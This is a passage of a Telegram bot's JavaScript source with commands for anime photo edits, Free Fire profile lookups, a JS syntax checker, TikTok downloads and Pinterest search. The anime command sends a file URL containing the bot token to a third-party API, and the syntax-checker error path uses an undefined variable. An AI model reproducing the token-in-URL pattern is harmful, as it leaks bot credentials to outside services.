                    reply_to_message_id: ctx.message.message_id
                }
            );
        }

        const fileId = reply.photo[reply.photo.length - 1].file_id;
        const file = await ctx.telegram.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const loading = await ctx.reply(
            `<blockquote>⏳ ᴘʀᴏᴄᴇssɪɴɢ ɪᴍᴀɢᴇ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );

        const { data } = await axios.get(
            "https://api.ikyyxd.my.id/edit/nanobananav3",
            {
                params: {
                    prompt: "change this photo to anime",
                    url: fileUrl
                }
            }
        );

        if (!data.status) {
            return ctx.telegram.editMessageText(
                chatId,
                loading.message_id,
                undefined,
                `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ᴘʀᴏᴄᴇss ɪᴍᴀɢᴇ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});

        await ctx.replyWithPhoto(data.result.result_url, {
            caption: `<blockquote>✅ sᴜᴄᴄᴇssғᴜʟʟʏ ᴄʜᴀɴɢᴇᴅ ᴘʜᴏᴛᴏ ᴛᴏ ᴀɴɪᴍᴇ.</blockquote>`,
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {
                            text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                            url: "https://t.me/rizohacker33",
                            style: "primary",
                            icon_custom_emoji_id: "5319301933645707826"
                        }
                    ]
                ]
            }
        });

    } catch (err) {
        await ctx.reply(
            `<blockquote>❌ ᴀɴ ᴇʀʀᴏʀ ᴏᴄᴄᴜʀʀᴇᴅ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }
});

bot.command(['stalkff', 'epep', 'ff'], async (ctx) => {
    const chatId = ctx.chat.id;
    const text = ctx.message.text || "";
    const match = text.match(/^\/(?:stalkff|epep|ff)(?:\s+(.+))?$/i);
    const uid = match && match[1] ? match[1].trim() : "";

    if (!uid) {
        return ctx.reply(
            `<blockquote>⚠️ ᴇɴᴛᴇʀ ғʀᴇᴇ ғɪʀᴇ ᴜɪᴅ.</blockquote>

<blockquote>ᴇxᴀᴍᴘʟᴇ :</blockquote>

<blockquote>/sᴛᴀʟᴋғғ 2400235763</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }

    const waitMsg = await ctx.reply(
        `<blockquote>🔍 ᴄʜᴇᴄᴋɪɴɢ ғʀᴇᴇ ғɪʀᴇ ᴀᴄᴄᴏᴜɴᴛ ᴅᴀᴛᴀ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id
        }
    );

    try {
        await ctx.telegram.sendChatAction(chatId, "upload_photo");

        const apiUrl = `https://api.ikyyxd.my.id/stalk/epepid?uid=${encodeURIComponent(uid)}`;
        const { data } = await axios.get(apiUrl, {
            timeout: 15000
        });

        if (!data || !data.status || !data.data) {
            return ctx.telegram.editMessageText(
                chatId,
                waitMsg.message_id,
                undefined,
                `<blockquote>❌ ᴅᴀᴛᴀ ғᴏʀ ᴜɪᴅ ${uid} ɴᴏᴛ ғᴏᴜɴᴅ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        const res = data.data;

        const nickname = escapeHtml(res.name || "-");
        const idAcc = escapeHtml(res.uid || uid);
        const level = escapeHtml(res.level || "-");
        const region = escapeHtml(res.region || "-");
        const likes = escapeHtml(res.Likes || "-");
        const brRankPoint = escapeHtml(res.br_rank_point || "-");
        const csRankPoint = escapeHtml(res.cs_rank_point || "-");
        const guildName = escapeHtml(res.guild_name || "-");
        const bannerImg = res.banner_image;

        await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});

        const captionText =
`<blockquote>🎮 sᴛᴀʟᴋ ғʀᴇᴇ ғɪʀᴇ</blockquote>

<blockquote>👤 ɴɪᴄᴋɴᴀᴍᴇ : ${nickname}</blockquote>

<blockquote>🆔 ᴜɪᴅ : ${idAcc}</blockquote>

<blockquote>🎖️ ʟᴇᴠᴇʟ : ${level}</blockquote>

<blockquote>📍 ʀᴇɢɪᴏɴ : ${region}</blockquote>

<blockquote>👍 ʟɪᴋᴇs : ${likes}</blockquote>

<blockquote>🏆 ʙʀ ᴘᴏɪɴᴛ : ${brRankPoint}</blockquote>

<blockquote>⚔️ ᴄs ᴘᴏɪɴᴛ : ${csRankPoint}</blockquote>

<blockquote>🏰 ɢᴜɪʟᴅ : ${guildName}</blockquote>`;

        if (bannerImg) {
            await ctx.replyWithPhoto(bannerImg, {
                caption: captionText,
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker33",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }).catch(async () => {
                await ctx.reply(captionText, {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id,
                    reply_markup: {
                        inline_keyboard: [
                            [
                                {
                                    text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                    url: "https://t.me/rizohacker33",
                                    style: "primary",
                                    icon_custom_emoji_id: "5319301933645707826"
                                }
                            ]
                        ]
                    }
                });
            });
        } else {
            await ctx.reply(captionText, {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker33",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            });
        }

    } catch (error) {
        console.error("Error /stalkff command:", error.message);

        await ctx.telegram.editMessageText(
            chatId,
            waitMsg.message_id,
            undefined,
            `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ɢᴇᴛ ᴀᴄᴄᴏᴜɴᴛ ᴅᴀᴛᴀ.</blockquote>

<blockquote>ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ.</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {});
    }
});

function toSmallCaps(text) {
    const map = {
        'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ғ', 'g': 'ɢ', 'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ', 'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ', 'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ',
        'A': 'ᴀ', 'B': 'ʙ', 'C': 'ᴄ', 'D': 'ᴅ', 'E': 'ᴇ', 'F': 'ғ', 'G': 'ɢ', 'H': 'ʜ', 'I': 'ɪ', 'J': 'ᴊ', 'K': 'ᴋ', 'L': 'ʟ', 'M': 'ᴍ', 'N': 'ɴ', 'O': 'ᴏ', 'P': 'ᴘ', 'Q': 'ǫ', 'R': 'ʀ', 'S': 'ꜱ', 'T': 'ᴛ', 'U': 'ᴜ', 'V': 'ᴠ', 'W': 'ᴡ', 'X': 'x', 'Y': 'ʏ', 'Z': 'ᴢ'
    };
    return text.split('').map(ch => map[ch] || ch).join('');
}

function escapeHtml(str) {
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

bot.command('cekfunc', async (ctx) => {
    const chatId = ctx.chat.id;
    const user = ctx.from;
    const username = user.username ? `@${user.username}` : user.first_name || "User";
    const token = ctx.telegram.token;
    const msg = ctx.message;

    if (!msg.reply_to_message) {
        return ctx.reply("<blockquote>❌ ғᴀɪʟᴇᴅ. ᴘʟᴇᴀsᴇ ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴄᴏᴅᴇ ᴛᴇxᴛ ᴏʀ ᴀ (.ᴊs) ᴄᴏᴅᴇ ғɪʟᴇ ᴡɪᴛʜ /ᴄᴇᴋғᴜɴᴄ</blockquote>", { parse_mode: "HTML" });
    }

    let codeToCheck = "";
    let funcName = "";
    const replyMsg = msg.reply_to_message;

    try {
        const prosesMsg = await ctx.replyWithSticker("CAACAgIAAxkBAAEruXhqSMtyQ-jLc3Kym-SkdNz4SxG92gACtCMAAphLKUjeub7NKlvk2TwE");

        if (replyMsg.document) {
            const doc = replyMsg.document;
            funcName = doc.file_name || "file.js";
            if (!funcName.endsWith('.js')) {
                await ctx.telegram.deleteMessage(chatId, prosesMsg.message_id).catch(() => {});
                return ctx.reply("<blockquote>❌ ᴛʜᴇ ʀᴇᴘʟɪᴇᴅ ғɪʟᴇ ᴍᴜsᴛ ʙᴇ ɪɴ ᴊᴀᴠᴀsᴄʀɪᴘᴛ (ᴊs) ғᴏʀᴍᴀᴛ</blockquote>", { parse_mode: "HTML" });
            }
            const fileLink = await ctx.telegram.getFileLink(doc.file_id);
            const responseStream = await axios.get(fileLink.href, { responseType: 'stream' });
            const chunks = [];
            for await (const chunk of responseStream.data) chunks.push(chunk);
            codeToCheck = Buffer.concat(chunks).toString("utf-8");
        } else if (replyMsg.text) {
            codeToCheck = replyMsg.text;
            funcName = "Reply text";
        } else {
            await ctx.telegram.deleteMessage(chatId, prosesMsg.message_id).catch(() => {});
            return ctx.reply("<blockquote>❌ ᴛʜᴇ ʀᴇᴘʟɪᴇᴅ ᴍᴇᴅɪᴀ ɪs ɴᴏᴛ sᴜᴘᴘᴏʀᴛᴇᴅ. ᴍᴜsᴛ ʙᴇ ᴄᴏᴅᴇ ᴛᴇxᴛ ᴏʀ ᴀ .ᴊs ғɪʟᴇ</blockquote>", { parse_mode: "HTML" });
        }

        const vm = require('vm');
        try {
            new vm.Script(codeToCheck, { filename: 'checked_file.js' });

            const successHtml = `<tg-collage>
<img src="https://files.catbox.moe/5f4vxu.png"/>
</tg-collage>
<h3> ${toSmallCaps('✅ YEEY FUNCTION IS SAFE')} </h3>

<table border="2">
<tr><th>${toSmallCaps('Info')}</th><th>${toSmallCaps('Detail')}</th></tr>
<tr><td>${toSmallCaps('Command')}</td><td><code>/cekfunc</code></td></tr>
<tr><td>${toSmallCaps('Source')}</td><td><code>${toSmallCaps(escapeHtml(funcName))}</code></td></tr>
<tr><td>${toSmallCaps('Status')}</td><td>${toSmallCaps('Function is safe')}</td></tr>
<tr><td>${toSmallCaps('CREATED')}</td><td>${toSmallCaps(escapeHtml(username))}</td></tr>
</table>

<ul>
  <li><input type="checkbox" checked> ${toSmallCaps('Syntax function valid')}</li>
  <li><input type="checkbox" checked> ${toSmallCaps('No error detected')}</li>
</ul>
`;

            await ctx.telegram.deleteMessage(chatId, prosesMsg.message_id).catch(() => {});
            await axios.post(`https://api.telegram.org/bot${token}/sendRichMessage`, {
                chat_id: chatId,
                reply_parameters: { message_id: msg.message_id },
                rich_message: { html: successHtml },
                reply_markup: {
                    inline_keyboard: [
                        [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
                    ]
                }
            });

        } catch (syntaxError) {
            const stack = syntaxError.stack || "";
            const lines = stack.split('\n');
            let lineNum = 1, colNum = 1;
            const matchLine = lines[0] ? lines[0].match(/checked_file\.js:(\d+)/) : null;
            if (matchLine) lineNum = parseInt(matchLine[1]);
            if (lines[2]) {
                const caretIdx = lines[2].indexOf('^');
                if (caretIdx !== -1) colNum = caretIdx + 1;
            }
            const codeLines = codeToCheck.split('\n');
            const startLine = Math.max(1, lineNum - 3);
            const endLine = Math.min(codeLines.length, lineNum + 3);
            let snippetRows = "";
            for (let i = startLine; i <= endLine; i++) {
                const isTarget = i === lineNum;
                const linePrefix = isTarget ? `👉 <b>${i}</b>` : `${i}`;
                const lineContent = codeLines[i - 1] || "";
                snippetRows += `<tr><td>${linePrefix}</td><td><code>${escapeHtml(lineContent)}</code></td></tr>\n`;
            }

            const errorHtml = `<tg-collage>
<img src="https://files.catbox.moe/5f4vxu.png"/>
</tg-collage>
<h3> ${toSmallCaps('❌ ERROR DETECTED')} </h3>

<table border="2">
<tr><th>${toSmallCaps('Info')}</th><th>${toSmallCaps('Detail')}</th></tr>
<tr><td>${toSmallCaps('Command')}</td><td><code>/cekfunc</code></td></tr>
<tr><td>${toSmallCaps('Source')}</td><td>${toSmallCaps(escapeHtml(funcName))}</td></tr>
<tr><td>${toSmallCaps('Line')}</td><td><b>${lineNum}</b></td></tr>
<tr><td>${toSmallCaps('Column')}</td><td><b>${colNum}</b></td></tr>
<tr><td>${toSmallCaps('Error')}</td><td><code>${toSmallCaps(escapeHtml(syntaxError.message))}</code></td></tr>
</table><br/>

📌 <h3>${toSmallCaps('Code Snippet')}</h3>
<table border="2">
<tr><th>${toSmallCaps('Line')}</th><th>${toSmallCallsSafe ? 'Code' : 'Code'}</th></tr>
${snippetRows}
</table>

<ul>
  <li><input type="checkbox"> ${toSmallCaps('Syntax function valid')}</li>
  <li><input type="checkbox"> ${toSmallCaps('No error detected')}</li>
</ul>
`;

            await ctx.telegram.deleteMessage(chatId, prosesMsg.message_id).catch(() => {});
            await axios.post(`https://api.telegram.org/bot${token}/sendRichMessage`, {
                chat_id: chatId,
                reply_parameters: { message_id: msg.message_id },
                rich_message: { html: errorHtml },
                reply_markup: {
                    inline_keyboard: [
                        [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
                    ]
                }
            });
        }

    } catch (globalError) {
        ctx.reply(toSmallCaps(`❌ A fatal system error occurred while reading data: ${globalError.message}`));
    }
});

bot.hears(/^(?:\/tiktok(?:\s+\S+)?|https?:\/\/(?:vm\.tiktok\.com|vt\.tiktok\.com|www\.tiktok\.com)\/[^\s]+)$/, async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();

  const matchUrl = text.match(/(https?:\/\/(?:vm\.tiktok\.com|vt\.tiktok\.com|www\.tiktok\.com)\/[^\s]+)/);
  
  if (text.startsWith('/tiktok') && !matchUrl) {
    const petunjuk = `💡 HOW TO USE TIKTOK DOWNLOADER\n\nPlease use the command by including a TikTok video link/URL you want to download.\n\n📌 Example Usage:\n/tiktok https://vt.tiktok.com/abcde123/\n\nℹ️ Tip: You can also directly send/paste a TikTok link to this chat without typing /tiktok, the bot will automatically detect it!`;

    return ctx.reply(blockQuote(petunjuk), { parse_mode: "HTML" });
  }

  if (!matchUrl) return;

  const url = matchUrl[1];

  const loadingMsg = await ctx.reply(blockQuote("⏳ TikTok link detected, please wait..."), { parse_mode: "HTML" });

  const providers = [
    { name: "V3 (TikWM)", run: () => downloadV3(url, chatId, ctx) },
    { name: "V6 (HD Quality)", run: () => downloadV6(url, chatId, ctx) },
    { name: "V5 (Multi Complete)", run: () => downloadV5(url, chatId, ctx) },
    { name: "V1 (Support Slide)", run: () => downloadV1(url, chatId, ctx) },
    { name: "V2 (Support Slide)", run: () => downloadV2(url, chatId, ctx) },
    { name: "V4 (Backup)", run: () => downloadV4(url, chatId, ctx) }
  ];

  let success = false;

  for (const provider of providers) {
    try {
      console.log(`Trying Server ${provider.name}...`);
      success = await provider.run();
      if (success) {
        await ctx.telegram.editMessageText(
          chatId, 
          loadingMsg.message_id, 
          undefined, 
          blockQuote(`✅ Success via Server ${provider.name}!`), 
          { parse_mode: "HTML" }
        );
        setTimeout(() => {
          ctx.telegram.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
        }, 3000);
        break;
      }
    } catch (err) {
      console.error(`Failed on Server ${provider.name}:`, err.message);
    }
  }

  if (!success) {
    await ctx.telegram.editMessageText(
      chatId, 
      loadingMsg.message_id, 
      undefined, 
      blockQuote("❌ Failed to download TikTok video. All servers are down or video is private."), 
      { parse_mode: "HTML" }
    );
  }
});

async function downloadV3(url, chatId, ctx) {
  const { data } = await axios.get(`https://www.tikwm.com/api/`, { params: { url } });
  if (data.code !== 0) return false;

  const res = data.data;
  const rawCaption = `🎵 TikTok Downloader (V3)\n\n👤 Author : ${res.author.nickname}\n📌 Title : ${res.title || "No Title"}\n❤️ Likes : ${res.digg_count}\n💬 Comments : ${res.comment_count}\n🔁 Share : ${res.share_count}`;

  await ctx.replyWithVideo(res.play, { caption: blockQuote(rawCaption), parse_mode: "HTML" });

  if (res.music) {
    await ctx.replyWithAudio(res.music, {
      title: toSmallCaps(res.music_info?.title || "TikTok Audio"),
      performer: toSmallCaps(res.music_info?.author || "TikTok")
    });
  }
  return true;
}

async function downloadV6(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv4`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const rawCaption = `🎵 TikTok Downloader V6 (HD)\n\n👤 Author : ${res.author.nickname} (@${res.author.username})\n⏱ Duration : ${res.duration}s\n📦 Size : ${res.quality.size}\n📺 HD : ${res.quality.is_hd ? "Yes" : "No"}`;

  if (res.media?.nowm) {
    await ctx.replyWithVideo(res.media.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });
  } else if (res.media?.wm) {
    await ctx.replyWithVideo(res.media.wm, { caption: blockQuote(rawCaption + "\n🎬 (Watermark)"), parse_mode: "HTML" });
  }
  return true;
}

async function downloadV5(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv3`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const rawCaption = `🎵 TikTok Downloader V5\n\n👤 Author : ${res.creator.nickname} (@${res.creator.username})\n📌 Caption : ${res.caption || "-"}\n👁 Views : ${res.stats.views}\n❤️ Likes : ${res.stats.likes}`;

  if (res.download?.nowm) {
    await ctx.replyWithVideo(res.download.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });
  } else if (res.download?.wm) {
    await ctx.replyWithVideo(res.download.wm, { caption: blockQuote(rawCaption + "\n🎬 (Watermark)"), parse_mode: "HTML" });
  }

  if (res.download?.audio) {
    await ctx.replyWithAudio(res.download.audio, { 
      title: toSmallCaps("TikTok Audio"), 
      performer: toSmallCaps(res.creator.nickname) 
    });
  }
  return true;
}

async function downloadV1(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktok`, { params: { apikey: "kyzz", query: url } });
  if (!data.status) return false;

  const res = data.result;
  const media = [];

  if (res.video) {
    media.push({ type: "video", media: res.video, caption: blockQuote("🎵 TikTok Video (V1)") });
  }

  if (res.slides?.length) {
    res.slides.forEach((sl, idx) => {
      media.push({
        type: "photo",
        media: sl.img_result,
        caption: idx === 0 && !res.video ? blockQuote("🎵 TikTok Slide (V1)") : undefined
      });
    });
  }

  for (let i = 0; i < media.length; i += 10) {
    const batch = media.slice(i, i + 10);
    if (batch.length === 1) {
      if (batch[0].type === "video") {
        await ctx.replyWithVideo(batch[0].media, { caption: batch[0].caption, parse_mode: "HTML" });
      } else {
        await ctx.replyWithPhoto(batch[0].media, { caption: batch[0].caption, parse_mode: "HTML" });
      }
    } else {
      await ctx.telegram.sendMediaGroup(chatId, batch.map(m => ({ 
        type: m.type, 
        media: m.media, 
        caption: m.caption,
        parse_mode: "HTML"
      })));
    }
  }

  if (res.audio) {
    await ctx.replyWithAudio(res.audio, { caption: blockQuote("🎵 TikTok Audio"), parse_mode: "HTML" });
  }
  return true;
}

async function downloadV2(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv2`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const media = [];

  res.video?.forEach(v => media.push({ type: "video", media: v }));
  res.audio?.forEach(a => media.push({ type: "audio", media: a }));

  const rawCaption = res.title ? `🎵 ${res.title}` : undefined;
  const videos = media.filter(m => m.type === "video");

  if (videos.length > 0) {
    for (let i = 0; i < videos.length; i += 10) {
      const slice = videos.slice(i, i + 10);
      await ctx.telegram.sendMediaGroup(chatId, slice.map((m, idx) => ({
        type: "video",
        media: m.media,
        caption: i === 0 && idx === 0 && rawCaption ? blockQuote(rawCaption) : undefined,
        parse_mode: "HTML"
      })));
    }
  }

  const audios = media.filter(m => m.type === "audio");
  for (const a of audios) {
    await ctx.replyWithAudio(a.media);
  }
  return true;
}

async function downloadV4(url, chatId, ctx) {
  const { data } = await axios.get(`https://tikdown.ikyzxz.my.id/api/v1`, { params: { url } });
  if (!data.status) return false;

  const res = data; 
  const rawCaption = `🎵 TikTok Downloader V4\n\n📌 Title : ${res.title || "No Title"}\n👤 Author : ${res.author || "Unknown"}`;

  if (!res.download?.nowm) return false;

  await ctx.replyWithVideo(res.download.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });

  if (res.download?.mp3) {
    await ctx.replyWithAudio(res.download.mp3, {
      title: toSmallCaps(res.title || "TikTok Audio"),
      performer: toSmallCaps(res.author || "TikTok")
    });
  }
  return true;
}

const pinMemory = {};

function toSmallCaps(text) {
  const map = {
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ'
  };
  return text.split('').map(c => map[c] || c).join('');
}

function blockQuote(text) {
  return `<blockquote>${toSmallCaps(text)}</blockquote>`;
}

bot.command('pinterest', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text || "";
  const match = text.match(/^\/pinterest(?:\s+(.+))?/i);
  const query = match && match[1] ? match[1].trim() : "";
  
  const replyOpt = {
    reply_to_message_id: ctx.message.message_id,
    parse_mode: 'HTML'
  };

  if (!query) {
    return ctx.reply(
      blockQuote('❌ ᴇɴᴛᴇʀ ǫᴜᴇʀʏ!\n\n📌 ᴇxᴀᴍᴘʟᴇ:\n/pinterest anime girl\n/pinterest aesthetic wallpaper'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const loading = await ctx.reply(
    blockQuote('🔎 sᴇᴀʀᴄʜɪɴɢ ɪᴍᴀɢᴇs...'),
    { ...replyOpt, parse_mode: 'HTML' }
  );

  try {
    const { data } = await axios.get(
      'https://api.siputzx.my.id/api/s/pinterest',
      { params: { query, type: 'image' } }
    );

    if (!data?.data || data.data.length === 0) {
      await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
      return ctx.reply(
        blockQuote('❌ ɴᴏᴛ ғᴏᴜɴᴅ!\n📌 ᴛʀʏ ᴏᴛʜᴇʀ ᴋᴇʏᴡᴏʀᴅs: anime, wallpaper, aesthetic'),
        {
          ...replyOpt,
          reply_markup: {
            inline_keyboard: [
              [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
            ]
          }
        }
      );
    }

    const key = Math.random().toString(36).substring(2, 9);
      pinMemory[key] = {
      results: data.data.filter(v => v.image_url),
      index: 0,
      chatId,
      replyTo: ctx.message.message_id
    };

    await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
    await sendPin(ctx, key);

  } catch (err) {
    await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
    await ctx.reply(
      blockQuote('❌ ᴇʀʀᴏʀ ғᴇᴛᴄʜɪɴɢ ᴅᴀᴛᴀ!'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }
});

bot.action(/^pin_next_(.+)$/, async (ctx) => {
  const key = ctx.match[1];
  const chatId = ctx.chat.id;
  const messageId = ctx.callbackQuery.message.message_id;

  if (!pinMemory[key]) {
    return ctx.answerCbQuery(
      toSmallCaps('❌ Sesi hangus, silahkan cari ulang!'),
      { show_alert: true }
    );
  }

  await ctx.answerCbQuery(
    toSmallCaps('⏳ Mengambil 10 gambar berikutnya...')
  );

  await ctx.telegram.deleteMessage(chatId, messageId).catch(() => {});
  await sendPin(ctx, key);
});

// === SEND PIN ===
async function sendPin(ctx, key) {
  const data = pinMemory[key];
  const chatId = ctx.chat.id;

  if (!data) {
    return ctx.reply(
      blockQuote('❌ ᴅᴀᴛᴀ ᴇxᴘɪʀᴇᴅ ᴀᴛᴀᴜ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ!'),
      {
        reply_to_message_id: data?.replyTo,
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const replyOpt = {
    reply_to_message_id: data.replyTo,
    parse_mode: 'HTML'
  };

  const start = data.index;
  const end = start + 10;
  const slice = data.results.slice(start, end);

  if (!slice.length) {
    return ctx.reply(
      blockQuote('❌ sᴇᴍᴜᴀ ɢᴀᴍʙᴀʀ sᴜᴅᴀʜ ᴅɪᴛᴀᴍᴘɪʟᴋᴀɴ!'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const page = Math.floor(start / 10) + 1;
  const caption = blockQuote(`🐱 ᴘɪɴᴛᴇʀᴇsᴛ ʀᴇsᴜʟᴛ\n📌 ʜᴀʟᴀᴍᴀɴ: ${page}`);

  const media = slice.map((v, i) => ({
    type: 'photo',
    media: v.image_url,
    caption: i === 0 ? caption : undefined,
    parse_mode: 'HTML'
  }));

  try {
    await ctx.telegram.sendMediaGroup(chatId, media);
    data.index += 10;

    if (data.index >= data.results.length) {
      return ctx.reply(
        blockQuote('✨ sᴇᴍᴜᴀ ɢᴀᴍʙᴀʀ ᴛᴇʟᴀʜ ᴅɪᴛᴀᴍᴘɪʟᴋᴀɴ.'),
        {
          ...replyOpt,
          reply_markup: {
            inline_keyboard: [
              [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
            ]
          }
        }
      );
    }

    return ctx.reply(
      blockQuote('➡️ ᴛᴀᴍᴘɪʟᴋᴀɴ 10 ɢᴀᴍʙᴀʀ ʙᴇʀɪᴋᴜᴛɴʏᴀ?'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: 'ɴᴇxᴛ 10 ➡️', callback_data: `pin_next_${key}` }],
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );

  } catch (error) {
    console.error('Error sendMediaGroup:', error);
    await ctx.reply(
      blockQuote('❌ ɢᴀɢᴀʟ ᴍᴇɴɢɪʀɪᴍ ɢᴀᴍʙᴀʀ. ʙᴇʙᴇʀᴀᴘᴀ ᴜʀʟ ᴍᴜɴɢᴋɪɴ ᴋᴏʀᴜ🇵.'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }
}

bot.command(['ssipon', 'iqc'], async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text || "";
  const match = text.match(/^\/(?:ssipon|iqc)(?:\s+(.+))?$/i);
  const input = match && match[1] ? match[1].trim() : "";

  if (!input) {
    return ctx.reply(
      `<blockquote>⚠️ ꜰᴏʀᴍᴀᴛ ᴘᴇɴɢɢᴜɴᴀᴀɴ:

/ɪǫᴄ &lt;ᴛᴇᴋꜱ&gt;

ᴄᴏɴᴛᴏʜ:
